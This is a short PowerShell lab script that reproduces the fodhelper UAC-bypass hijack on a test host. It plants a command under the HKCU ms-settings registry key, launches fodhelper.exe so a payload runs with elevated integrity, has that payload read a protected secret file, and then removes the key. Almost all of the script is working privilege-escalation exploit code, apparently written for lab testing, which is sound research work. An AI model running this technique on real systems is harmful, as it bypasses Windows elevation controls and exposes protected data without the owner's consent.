# VSCT Lab — fodhelper hijack mechanism repro on win-ep-1 (run via SSH).
# Recreates the ms-settings hijack, launches fodhelper, and reports whether the
# payload .cmd executed. Leaves the registry key removed (cleanup) afterwards.
$ErrorActionPreference = 'Continue'
$pay = 'C:\Users\labadmin\vsct-payload.cmd'
$hproof = 'C:\Users\labadmin\vsct-payload-proof.txt'
Remove-Item $hproof -ErrorAction SilentlyContinue

$cmd = "whoami /groups > $hproof`r`ntype C:\vsct\protected\secret.txt >> $hproof"
Set-Content -Path $pay -Value $cmd -Encoding ASCII

$k = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
New-Item -Path $k -Force | Out-Null
Set-ItemProperty -Path $k -Name '(Default)' -Value $pay
New-ItemProperty -Path $k -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null

'== key values before launch:'
Get-ItemProperty $k | Format-List
'== current integrity of this session:'
whoami /groups | Select-String -Pattern 'Mandatory Label'

'== launching fodhelper...'
Start-Process 'C:\Windows\System32\fodhelper.exe'
Start-Sleep -Seconds 10
'== payload proof exists: ' + (Test-Path $hproof)
if (Test-Path $hproof) {
  Get-Content $hproof
} else {
  '== fodhelper still running? ' + ((Get-Process fodhelper -ErrorAction SilentlyContinue) -ne $null)
}
Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force -ErrorAction SilentlyContinue
'== repro done'
